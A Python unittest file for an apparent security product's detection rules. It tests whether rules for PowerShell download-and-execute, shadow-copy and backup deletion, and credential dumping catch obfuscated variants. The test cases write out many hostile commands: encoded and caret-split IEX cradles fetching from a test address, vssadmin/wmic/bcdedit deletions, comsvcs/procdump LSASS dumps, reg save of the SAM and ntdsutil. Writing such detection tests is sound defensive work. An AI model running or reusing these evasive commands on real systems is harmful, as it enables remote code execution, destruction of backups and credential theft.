"""The content rules survive the obfuscations defenders must handle, and attacker text never
selects their benign branches (review round 7, 2026-12-16).

services/fusion/rules_detections.py raises a row by what its command DOES: MR-1 PowerShell
that fetches and runs code, MR-2 commands that destroy recovery, MR-3 credential dumping.
Rounds 5 and 6 guarded the lowerings (catalogue and code); these rules had no mutation test.
Two directions:

  EVASION   a real attack command, rewritten the documented ways (Invoke-Obfuscation and
            Invoke-DOSfuscation shapes: carets, quote insertion, env-var substrings, set-and-
            call, backticks, '+' joins, -f reorders, -join, [char] codes, automatic-variable
            indexing; case, paths, .exe omitted, switch spellings; comments and padding;
            base64 of UTF-16LE, nested to the supported depth). Must still be found at its
            severity.
  LOWERING  attacker text imitating a benign branch (a printed example, a comment holding
            "/shadow=", "-WhatIf", a harmless prefix, a string handed to iex). Must not be
            read as text-only, selective or printed.

What cannot be decided statically (a key or a length known only at run time) must not be
lowered: MR-1 calls it "PowerShell runs code it builds at run time", medium (UNDECIDABLE).
Benign controls (Benign) stay quiet. On c9f5f034, 86 of the 149 tests failed: 83 attack
cases, 2 benign controls (a printed help text and a hunting script's patterns made MR-2
high) and the cheap-look guard (new code).
Synthetic hosts, users and addresses only (TEST-NET, example names).
"""
import base64
import os
import sys
import unittest

_HERE = os.path.dirname(os.path.abspath(__file__))
for _p in (_HERE, os.path.join(os.path.dirname(_HERE), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from test_fusion_rules_detections import HAY, PS, enc, fuse, hay, titled  # noqa: E402

URL = "http://198.51.100.7/a"
WC = f"(New-Object Net.WebClient).DownloadString('{URL}')"
CRADLE = f"IEX {WC}"
OBF_IN_BLOB = f"& ('ie'+'x') ({WC})"
REG_SAVE = r"reg save HKLM\SAM C:\t\s.hiv"
GUID = "{0a1b2c3d-1111-2222-3333-444455556666}"
LSASS = [{"Pid": 620, "Ppid": 500, "Name": "lsass.exe", "Exe": r"C:\Windows\System32\lsass.exe",
          "CreateTime": "2026-03-01T08:00:00Z", "_hostname": "WS01", "_client_id": "C.WS01"}]


def b64(s, codec="utf-16le"):
    return base64.b64encode(s.encode(codec)).decode()


def rows(cmd, title="Suspicious Command", level="medium", extra=None):
    fs = fuse({HAY: [hay(title, cmd, level=level)], **(extra or {})})
    return fs


def mr1(cmd, **kw):
    return [(f.title.split(" — ")[0].replace(" on WS01", ""), f.severity)
            for f in titled(rows(cmd, **kw), "PowerShell")]


def mr2(cmd, **kw):
    return [f.severity for f in titled(rows(cmd, **kw), "Recovery-inhibiting")]


def mr3(cmd, **kw):
    return [(f.title.split(":")[0], f.severity)
            for f in rows(cmd, extra={"Windows.System.Pslist": LSASS}, **kw)
            if f.title.startswith(("Credential dumping", "Process memory dump"))]


DX = [("PowerShell download-and-execute", "high")]
DX_DECODED = [("PowerShell decodes to download-and-execute", "high")]
CRED = [("Credential dumping", "high")]


def _add(cls, prefix, cases, check):
    for name, args in cases.items():
        def t(self, a=args):
            check(self, *a)
        t.__name__ = f"test_{prefix}_{name}"
        setattr(cls, t.__name__, t)


# ------------------------------------------------------------------ MR-1 download-and-execute

MR1_EVASION = {
    "upper_case": (CRADLE.upper(), DX),
    "backticks": (f"I`E`X (New-Object Net.WebClient).Down`load`Str`ing('{URL}')", DX),
    "single_quoted_method": (f"(New-Object Net.WebClient).'DownloadString'('{URL}') | IEX", DX),
    "double_quoted_method": (f"IEX (New-Object Net.WebClient).\"DownloadString\"('{URL}')", DX),
    "concat_method": (f"IEX (New-Object Net.WebClient).('Down'+'load'+'String').Invoke('{URL}')", DX),
    "concat_iex": (f"& ('I'+'EX') ({WC})", DX),
    "format_iex": (f"& (\"{{1}}{{0}}\" -f 'X','IE') ({WC})", DX),
    "format_method": (f"IEX (New-Object Net.WebClient).(\"{{0}}{{2}}{{1}}\" -f 'Down','tring','loadS')('{URL}')", DX),
    "join_unary": (f"&(-join('i','e','x')) (iwr {URL} -UseBasicParsing)", DX),
    "join_binary": (f"& (('i','e','x') -join '') (irm {URL})", DX),
    "char_codes": (f"& ([char]105+[char]101+[char]120) ({WC})", DX),
    "char_array": (f"& ([string]::Join('', [char[]](73,69,88))) ({WC})", DX),
    "shellid_index": (f".( $ShellId[1]+$ShellId[13]+'x') ({WC})", DX),
    "comspec_index": (f"&( $env:ComSpec[4,15,25]-Join'') ({WC})", DX),
    "pshome_index": (f"& ($PSHome[21]+$PSHome[30]+'x') ({WC})", DX),
    "public_index": (f"& ($env:Public[13]+$env:Public[5]+'x') ({WC})", DX),
    "verbosepreference_index": (f"& ( $VerbosePreference.ToString()[1,3]+'x'-Join'') ({WC})", DX),
    "mdr_variable_name": (f"& ((Get-Variable '*mdr*').Name[3,11,2]-Join'') ({WC})", DX),
    "reversed_literal": (f"& (-join 'xei'[2..0]) ({WC})", DX),
    "caret_cmd_layer": (f"cmd.exe /c p^owersh^ell -nop -c i^ex(i^wr {URL})", DX),
    "cmd_env_substring": (f"cmd /c powershell -c \"iex (New-Object Net.WebClient).Download%COMSPEC:~11,1%tring('{URL}')\"",
                          DX),
    "cmd_set_delayed": (f"cmd /V:ON /c \"set f=DownloadString&& powershell -c iex (New-Object Net.WebClient).!f!('{URL}')\"",
                        DX),
    "flag_ec": (f"{PS} -nop -w hidden -ec {enc(CRADLE)}", DX_DECODED),
    "flag_enc": (f"{PS} -NoP -W Hidden -Enc {enc(CRADLE)}", DX_DECODED),
    "flag_full": (f"{PS} -EncodedCommand {enc(CRADLE)}", DX_DECODED),
    "flag_prefix": (f"{PS} -EncodedC {enc(CRADLE)}", DX_DECODED),
    "flag_slash": (f"{PS} /enc {enc(CRADLE)}", DX_DECODED),
    "flag_en_dash": (f"{PS} \u2013e {enc(CRADLE)}", DX_DECODED),
    "binary_bare": (f"powershell -enc {enc(CRADLE)}", DX_DECODED),
    "binary_wow64": (rf"C:\Windows\SysWOW64\WindowsPowerShell\v1.0\PowerShell.EXE -enc {enc(CRADLE)}", DX_DECODED),
    "binary_pwsh": (f"pwsh -ec {enc(CRADLE)}", DX_DECODED),
    "caret_in_blob": (f"cmd /c powershell -enc {enc(CRADLE)[:12]}^{enc(CRADLE)[12:]}", DX_DECODED),
    "nested_depth_2": (f"{PS} -ec {enc(f'powershell -enc {enc(CRADLE)}')}", DX_DECODED),
    "nested_depth_3": (f"{PS} -ec {enc('powershell -enc ' + enc(f'powershell -enc {enc(CRADLE)}'))}", DX_DECODED),
    "from_base64_utf16": (f"iex ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('{b64(WC)}')))",
                          DX_DECODED),
    "from_base64_split": (f"iex ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String("
                          f"'{b64(WC)[:20]}'+'{b64(WC)[20:]}')))", DX_DECODED),
    "obfuscated_inside_blob": (f"{PS} -enc {enc(OBF_IN_BLOB)}", DX_DECODED),
    "comments_inside": (f"IEX <# fetch the update #> ((New-Object Net.WebClient).DownloadString(<# mirror #>'{URL}'))",
                        DX),
    "space_padding": (f"IEX (" + " " * 400 + f"{WC})", DX),
    "comment_padding": (f"IEX (<# {'x' * 400} #> {WC})", DX),
    "variable_padding": (f"$u = {WC}; " + "$n = 0; " * 60 + "IEX $u", DX),
    "pipe_padding": (f"(iwr {URL} -UseBasicParsing).Content" + " " * 400 + "| IEX", DX),
    "scriptblock_create": (f"& ([scriptblock]::Create((irm {URL})))", DX),
    "invoke_script": (f"$ExecutionContext.InvokeCommand.InvokeScript((irm {URL}))", DX),
    "pipe_to_powershell": (f"(iwr {URL} -UseBasicParsing).Content | powershell -NoProfile -", DX),
    "curl_alias": (f"iex (curl {URL} -UseBasicParsing).Content", DX),
}

MR1_LOWERING = {
    "printed_example_then_payload": (f"Write-Output 'Example: iex (iwr https://example.org/x)'; {CRADLE}", DX),
    "payload_then_printed": (f"{CRADLE}; Write-Host 'done: iex (iwr https://example.org/x)'", DX),
    "comment_after_payload": (f"{CRADLE} # example only, not run", DX),
    "string_handed_to_iex": ("iex 'iex (New-Object Net.WebClient).DownloadString(''" + URL + "'')'", DX),
    "string_in_variable_handed_to_iex": ("$c = 'IEX (New-Object Net.WebClient).DownloadString(''" + URL
                                         + "'')'; Invoke-Expression $c", DX),
    "printed_piped_to_iex": ("Write-Output 'IEX (New-Object Net.WebClient).DownloadString(''" + URL + "'')' | IEX", DX),
    "echo_piped_to_powershell": (f"cmd /c echo {CRADLE} | powershell -", DX),
    "argument_list_string": ("Start-Process powershell -ArgumentList '-nop -c IEX (New-Object Net.WebClient)"
                             ".DownloadString(''" + URL + "'')'", DX),
    "printed_through_parens": (f"Write-Output ({CRADLE})", DX),
    "printed_into_a_script": ("Write-Output 'IEX (New-Object Net.WebClient).DownloadString(''" + URL
                              + "'')' > C:\\Users\\Public\\u.ps1", DX),
    "scheduled_task_argument": (f"schtasks /create /tn upd /tr 'powershell -c iex(iwr {URL})' /sc daily", DX),
}


class DownloadExecute(unittest.TestCase):
    def check(self, cmd, want):
        self.assertEqual(mr1(cmd), want, cmd[:300])


_add(DownloadExecute, "evasion", MR1_EVASION, DownloadExecute.check)
_add(DownloadExecute, "lowering", MR1_LOWERING, DownloadExecute.check)


class DownloadExecuteUndecidable(unittest.TestCase):
    """A payload decoded with a key, or reversed by a length, only at run time: it cannot be
    read statically. Never text-only and never dropped: medium, and a source row rated higher
    keeps its own rating."""

    RUNTIME = [("PowerShell runs code it builds at run time", "medium")]
    BXOR = ("$k = 0x25; $b = [byte[]](0x4c,0x40,0x5d) | % { $_ -bxor $k }; "
            "iex ([Text.Encoding]::ASCII.GetString($b))")
    REVERSE = "$r = Get-Content $env:TEMP\\r.txt; iex ($r[-1..-($r.Length)] -join '')"

    def test_xor_decoded_payload(self):
        self.assertEqual(mr1(self.BXOR), self.RUNTIME)

    def test_reversed_by_length(self):
        self.assertEqual(mr1(self.REVERSE), self.RUNTIME)

    def test_a_high_source_row_keeps_its_rating(self):
        self.assertEqual([f.severity for f in rows(self.BXOR, level="high")
                          if "Suspicious Command" in f.title], ["high"])

    def test_below_the_floor_it_is_kept_not_dropped(self):
        self.assertEqual(mr1(self.BXOR, level="informational"), self.RUNTIME)


# ------------------------------------------------------------------ MR-2 recovery inhibition

MR2_EVASION = {
    "upper_case": "VSSADMIN.EXE DELETE SHADOWS /ALL /QUIET",
    "full_path": r"C:\Windows\System32\vssadmin.exe delete shadows /all /quiet",
    "quoted_wow64_path": r'"C:\Windows\SysWOW64\vssadmin.exe" delete shadows /all /quiet',
    "carets": "cmd /c v^ss^admin del^ete sha^dows /a^ll /q^uiet",
    "quote_insertion": 'cmd /c vss"adm"in "delete" "shadows" "/all" /quiet',
    "env_substring": "cmd /c v%COMSPEC:~11,1%sadmin delete shadows /all /quiet",
    "set_and_call": 'cmd /c "set a=vssad&& set b=min&& call %a%%b% delete shadows /all /quiet"',
    "set_delayed": 'cmd /v:on /c "set a=vss&& set b=admin&& !a!!b! delete shadows /all /quiet"',
    "padding": "vssadmin    delete     shadows      /all     /quiet",
    "wmic": "wmic.exe shadowcopy delete /nointeractive",
    "wmic_node_upper": "WMIC /node:localhost SHADOWCOPY DELETE",
    "ps_concat_class": "Get-WmiObject ('Win32_Shadow'+'Copy') | ForEach-Object { $_.Delete() }",
    "ps_cim": "Get-CimInstance Win32_ShadowCopy | Remove-CimInstance",
    "ps_call_concat": "& ('vss'+'admin') delete shadows /all /quiet",
    "ps_call_format": "& (\"{1}{0}\" -f 'admin','vss') delete shadows /all /quiet",
    "ps_backticks": "v`ssadmin del`ete shadows /all /quiet",
    "bcdedit_quoted": 'bcdedit.exe /set "{default}" recoveryenabled No',
    "bcdedit_dash": "bcdedit -set {current} bootstatuspolicy ignoreallfailures",
    "bcdedit_carets": "b^cdedit /set {default} recoveryenabled no",
    "wbadmin_upper": "wbadmin.exe DELETE CATALOG -quiet",
    "wbadmin_systemstate": "wbadmin delete systemstatebackup -keepversions:0",
    "resize_colon": "vssadmin resize shadowstorage /for=C: /on=C: /maxsize:401MB",
    "encoded_ec": f"{PS} -ec {enc('vssadmin delete shadows /all /quiet')}",
    "encoded_nested": f"{PS} -ec {enc('powershell -enc ' + enc('vssadmin delete shadows /all /quiet'))}",
}

MR2_LOWERING = {
    "comment_holds_shadow_id": f"vssadmin delete shadows /for=C: /quiet # /shadow={GUID}",
    "block_comment_holds_oldest": "vssadmin delete shadows /for=C: <# /oldest #> /quiet",
    "all_beside_shadow_id": f"vssadmin delete shadows /all /shadow={GUID} /quiet",
    "wmic_predicate_in_comment": f"wmic shadowcopy delete /nointeractive # where ID='{GUID}'",
    "ps_filter_in_comment": f"Get-WmiObject Win32_ShadowCopy <# -Filter \"ID='{GUID}'\" #> | Remove-WmiObject",
    "whatif_in_comment": "Get-WmiObject Win32_ShadowCopy | Remove-WmiObject # -WhatIf",
    "whatif_in_string": "Get-WmiObject Win32_ShadowCopy | Remove-WmiObject; Write-Output '-WhatIf'",
    "harmless_prefix": "vssadmin list shadows & vssadmin delete shadows /all /quiet",
    "printed_selective_then_real": "echo vssadmin delete shadows /oldest & vssadmin delete shadows /all /quiet",
    "printed_piped_to_cmd": "echo vssadmin delete shadows /all /quiet | cmd",
    "printed_into_a_batch": "echo vssadmin delete shadows /all /quiet > C:\\Users\\Public\\c.bat",
    "string_handed_to_iex": "iex 'vssadmin delete shadows /all /quiet'",
    "hash_is_no_comment_to_cmd": "cmd /c whoami #x & vssadmin delete shadows /all /quiet",
}


class RecoveryInhibition(unittest.TestCase):
    def check(self, cmd, title="Shadow Copies Deletion"):
        self.assertEqual(mr2(cmd, title=title), ["high"], cmd)


_add(RecoveryInhibition, "evasion", {k: (v,) for k, v in MR2_EVASION.items()}, RecoveryInhibition.check)
_add(RecoveryInhibition, "lowering", {k: (v,) for k, v in MR2_LOWERING.items()}, RecoveryInhibition.check)


class RecoveryFleet(unittest.TestCase):
    """The fleet counterweight keys on the whole command: an attacker's edit of the routine's
    command is its own key, and a one-day push stays high."""
    HOSTS = [f"PC{i:02d}" for i in range(12)]
    ROUTINE = "wbadmin delete catalog -quiet"

    def fleet(self, attack_cmd):
        rs = [hay("Other Rule", "notepad.exe", host=h) for h in self.HOSTS]
        rs += [hay("Backup Catalog Deleted", self.ROUTINE, host=h, ts=f"2026-03-0{d}T02:00:00Z")
               for h in self.HOSTS[:8] for d in (2, 4, 6)]
        rs.append(hay("Backup Catalog Deleted", attack_cmd, host="PC11", ts="2026-03-07T03:00:00Z"))
        return titled(fuse({HAY: rs}), "Recovery-inhibiting")

    def test_routine_is_medium(self):
        fs = self.fleet(self.ROUTINE)
        self.assertTrue(fs and all(f.severity == "medium" for f in fs), [(f.title, f.severity) for f in fs])

    def test_an_appended_comment_is_its_own_command(self):
        fs = self.fleet(self.ROUTINE + " # same as the nightly job")
        self.assertIn("high", [f.severity for f in fs if "asset:endpoint:C.PC11" in f.asset_ids])

    def test_obfuscated_copy_of_the_routine_is_the_routine(self):
        # carets change nothing cmd runs: the same command, the same verdict (residual, by design)
        fs = self.fleet("wba^dmin delete catalog -quiet")
        self.assertEqual({f.severity for f in fs}, {"medium"})


# ------------------------------------------------------------------ MR-3 credential dumping

MR3_EVASION = {
    "comsvcs_upper": (r"RUNDLL32.EXE C:\WINDOWS\SYSTEM32\COMSVCS.DLL, MINIDUMP 620 C:\T\L.DMP FULL", CRED),
    "comsvcs_ordinal": (r"rundll32 comsvcs.dll,#24 620 C:\t\a.bin full", CRED),
    "comsvcs_ordinal_plus": (r"rundll32 comsvcs.dll,#+24 620 C:\t\a.bin full", CRED),
    "comsvcs_ordinal_padded": (r"rundll32 comsvcs.dll,#0024 620 C:\t\a.bin full", CRED),
    "comsvcs_ordinal_wrapped": (r"rundll32 comsvcs.dll,#-4294967272 620 C:\t\a.bin full", CRED),
    "comsvcs_minidumpw": (r"rundll32 C:\Windows\System32\comsvcs.dll MiniDumpW 620 C:\t\l.dmp full", CRED),
    "comsvcs_carets": (r"cmd /c rundll32 com^svcs.dll, Mini^Dump 620 C:\t\l.dmp full", CRED),
    "comsvcs_quotes": (r'rundll32 "C:\Windows\System32\comsvcs.dll", "MiniDump" 620 C:\t\l.dmp full', CRED),
    "comsvcs_wow64_env": (r"rundll32 %windir%\SysWOW64\comsvcs.dll, MiniDump 620 C:\t\l.dmp full", CRED),
    "comsvcs_ps_lsass": (r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump (Get-Process lsass).Id "
                         r"C:\t\l.dmp full", CRED),
    "comsvcs_renamed_copy": (r"cmd /c copy C:\Windows\System32\comsvcs.dll C:\t\c.dll & rundll32 C:\t\c.dll, "
                             r"MiniDump 620 C:\t\l.dmp full", CRED),
    "comsvcs_ps_concat": (r"& ('rund'+'ll32') ('coms'+'vcs.dll,MiniDump') 620 C:\t\l.dmp full", CRED),
    "procdump_slash": (r"procdump64.exe -accepteula /ma lsass.exe C:\t\l.dmp", CRED),
    "procdump_renamed": (r"C:\t\pd.exe -accepteula -ma lsass.exe C:\t\l.dmp", CRED),
    "procdump_by_pid": (r"procdump.exe -accepteula -ma 620 C:\t\l.dmp", CRED),
    "procdump_miniplus": (r"procdump -mp lsass C:\t\l.dmp", CRED),
    "reg_long_root": (r"reg save HKEY_LOCAL_MACHINE\SAM C:\t\s.hiv", CRED),
    "reg_trailing_backslash": (r"reg.exe save HKLM\SAM\ C:\t\s.hiv /y", CRED),
    "reg_carets": (r"cmd /c r^eg sa^ve HK^LM\S^AM C:\t\s.hiv", CRED),
    "reg_quoted_words": (r'reg "save" "HKLM\SECURITY" C:\t\x.hiv', CRED),
    "reg_wow64_upper": (r"C:\Windows\SysWOW64\REG.EXE SAVE HKLM\SYSTEM C:\t\y.hiv", CRED),
    "reg_set_and_call": (r'cmd /c "set r=reg&& set h=HKLM\SAM&& call %r% save %h% C:\t\s.hiv"', CRED),
    "reg_ps_call_concat": (r"& ('r'+'eg') save ('HKLM\'+'SAM') C:\t\s.hiv", CRED),
    "ntdsutil_quoted": (r'ntdsutil.exe "activate instance ntds" "ifm" "create full C:\t" quit quit', CRED),
    "ntdsutil_abbreviated": (r'ntdsutil "ac i ntds" i "cr fu C:\t" q q', CRED),
    "ntdsutil_carets": (r'cmd /c ntds^util "ac i ntds" "ifm" "create full C:\t" q q', CRED),
    "encoded": (f"{PS} -enc {enc(REG_SAVE)}", CRED),
}

MR3_LOWERING = {
    "printed_piped_to_cmd": (r"echo reg save HKLM\SAM C:\t\s.hiv | cmd", CRED),
    "printed_into_a_batch": (r"echo reg save HKLM\SAM C:\t\s.hiv > C:\t\b.bat & C:\t\b.bat", CRED),
    "printed_example_then_real": (r"Write-Output 'reg save HKLM\SAM x'; reg save HKLM\SAM C:\t\s.hiv", CRED),
    "string_handed_to_iex": (r"iex 'reg save HKLM\SAM C:\t\s.hiv'", CRED),
    "string_in_variable_handed_to_iex": (r"$c = 'reg save HKLM\SAM C:\t\s.hiv'; iex $c", CRED),
    "printed_through_parens": (r"Write-Output (reg save HKLM\SAM C:\t\s.hiv)", CRED),
    "loop_word_echo": (r"for %i in (echo) do reg save HKLM\SAM C:\t\s.hiv", CRED),
    "block_after_echo": (r"if (1) { echo ok } reg save HKLM\SAM C:\t\s.hiv", CRED),
    "quoted_argument": (r"rundll32 'C:\Windows\System32\comsvcs.dll,MiniDump' 620 C:\t\l.dmp full", CRED),
    "hash_is_no_comment_to_cmd": (r"cmd /c whoami #x & reg save HKLM\SAM C:\t\s.hiv", CRED),
    "unclosed_quote_in_cmd_echo": (r"cmd /c echo don't & reg save HKLM\SAM C:\t\s.hiv", CRED),
    "quote_across_cmd_separator": (r"cmd /c echo 'x & reg save HKLM\SAM C:\t\s.hiv & echo y'", CRED),
    "variable_via_invoke_expression_command": (r"$c = 'reg save HKLM\SAM C:\t\s.hiv'; Invoke-Expression -Command $c",
                                               CRED),
}


class CredentialDumping(unittest.TestCase):
    def check(self, cmd, want):
        self.assertEqual(mr3(cmd), want, cmd)


_add(CredentialDumping, "evasion", MR3_EVASION, CredentialDumping.check)
_add(CredentialDumping, "lowering", MR3_LOWERING, CredentialDumping.check)


class CheapLookCoversEveryCase(unittest.TestCase):
    """Every reader first takes a cheap look (`hint` in rules_find/shell.rs) and skips a row without a word it needs
    or an obfuscation _deobf resolves; a case the look missed would be dropped unread."""

    def test_every_attack_case_passes_the_look(self):
        from _engine import D as R
        cmds = [c for c, _ in list(MR1_EVASION.values()) + list(MR1_LOWERING.values())
                + list(MR3_EVASION.values()) + list(MR3_LOWERING.values())]
        cmds += list(MR2_EVASION.values()) + list(MR2_LOWERING.values())
        cmds += [DownloadExecuteUndecidable.BXOR, DownloadExecuteUndecidable.REVERSE]
        # round 9: shapes _deobf resolved that the look turned away
        cmds += [r'cmd.exe /v:on /c "!os:Windows_NT=vss!!os:Windows_NT=admin! delete shadows /all /quiet"',
                 r'cmd.exe /v:on /c "!programdata:~4,1!!comspec:~-1!!programdata:~6,1! save HKLM\SAM C:\t\s.hiv"',
                 "& (('iw')+('r')) http://198.51.100.7/a.ps1 | & (('ie')+('x'))",
                 "& ('{0,1}{1,1}' -f 'iw','r') http://198.51.100.7/a.ps1",
                 "& ('{1:}{0:}' -f 'admin','vss') delete shadows /all /quiet",
                 "& ([string]::Join('',('i','e','x'))) (iwr http://198.51.100.7/a.ps1)",
                 r"& (('re')+('g')) save HKLM\SAM C:\t\s.hiv",
                 "& ('xi'[1]+'ex') (iwr http://198.51.100.7/a.ps1)"]
        self.assertEqual([c for c in cmds if not R._rule_text(c)[5]], [])


# ------------------------------------------------------------------ benign controls

class Benign(unittest.TestCase):
    def test_monitoring_agent_encoded_get_service(self):
        benign = "[Console]::OutputEncoding=[Text.Encoding]::UTF8; Get-Service | ConvertTo-Json"
        self.assertEqual(mr1(f"{PS} -NoProfile -NonInteractive -EncodedCommand {enc(benign)}"), [])

    def test_printed_help_text_is_at_most_text(self):
        for cmd in ("Write-Output 'iex (iwr https://example.org/script)'",
                    'Write-Host "Usage: iex (iwr <url>) installs the tool"',
                    "# iex (New-Object Net.WebClient).DownloadString('http://example.org/x')\nGet-Date"):
            self.assertEqual({s for _, s in mr1(cmd)} - {"medium"}, set(), cmd)

    def test_hunting_script_patterns_are_not_execution(self):
        for cmd in ("if ($line -match 'DownloadString' -and $line -match 'iex') { $hits++ }",
                    "Select-String -Path *.ps1 -Pattern 'iex (New-Object Net.WebClient).DownloadString'",
                    r"if ($c -like '*reg save HKLM\SAM*' -or $c -like '*vssadmin delete shadows*') { $n++ }"):
            self.assertEqual({s for _, s in mr1(cmd)} - {"medium"}, set(), cmd)
            self.assertEqual(mr3(cmd), [], cmd)
            self.assertEqual(mr2(cmd), [], cmd)

    def test_installer_download_and_local_iex(self):
        self.assertEqual(mr1("Invoke-WebRequest https://downloads.example.com/agent.msi -OutFile agent.msi"), [])
        script = ("$cfg = Get-Content C:\\ProgramData\\agent\\cfg.ps1 -Raw; iex $cfg\n" + "# pad\n" * 80
                  + "$wc = New-Object Net.WebClient; $wc.DownloadFile('https://downloads.example.com/a.msi', 'a.msi')")
        self.assertEqual(mr1(f"{PS} -enc {enc(script)}"), [])

    def test_vssadmin_housekeeping(self):
        for cmd in ("vssadmin create shadow /for=C:", "vssadmin list shadows",
                    "vssadmin resize shadowstorage /for=C: /on=C: /maxsize=10%",
                    "vssadmin resize shadowstorage /for=C: /on=C: /maxsize=UNBOUNDED",
                    "wbadmin start backup -backupTarget:E: -include:C: -quiet"):
            self.assertEqual(mr2(cmd, title="Shadow Copy Activity"), [], cmd)
        for cmd in ("vssadmin delete shadows /for=C: /oldest /quiet",
                    f"vssadmin delete shadows /shadow={GUID} /quiet",
                    f"vssadmin delete shadows /shadow=\"{GUID}\" /quiet"):
            self.assertEqual(mr2(cmd), ["medium"], cmd)

    def test_printed_help_text_is_not_a_recovery_command(self):
        for cmd in ('Write-Host "To free space run: vssadmin delete shadows /oldest"',
                    "echo vssadmin delete shadows /all removes every copy",
                    "Write-Host ('Usage: vssadmin delete shadows /all /quiet')"):
            self.assertEqual(mr2(cmd), [], cmd)

    def test_printed_and_unrelated_credential_shapes(self):
        for cmd in (r"echo reg save HKLM\SAM C:\t\s.hiv",
                    r'Write-Host "Example: reg save HKLM\SAM C:\backup\sam.hiv"',
                    r"reg save HKLM\SOFTWARE\Vendor C:\t\v.hiv", "procdump -ma notepad.exe C:\\t\\n.dmp",
                    r"rundll32.exe C:\Windows\System32\comsvcs.dll,ServiceMain",
                    r'ntdsutil "ac i ntds" "files" "info" q q'):
            self.assertEqual(mr3(cmd), [], cmd)


if __name__ == "__main__":
    unittest.main()
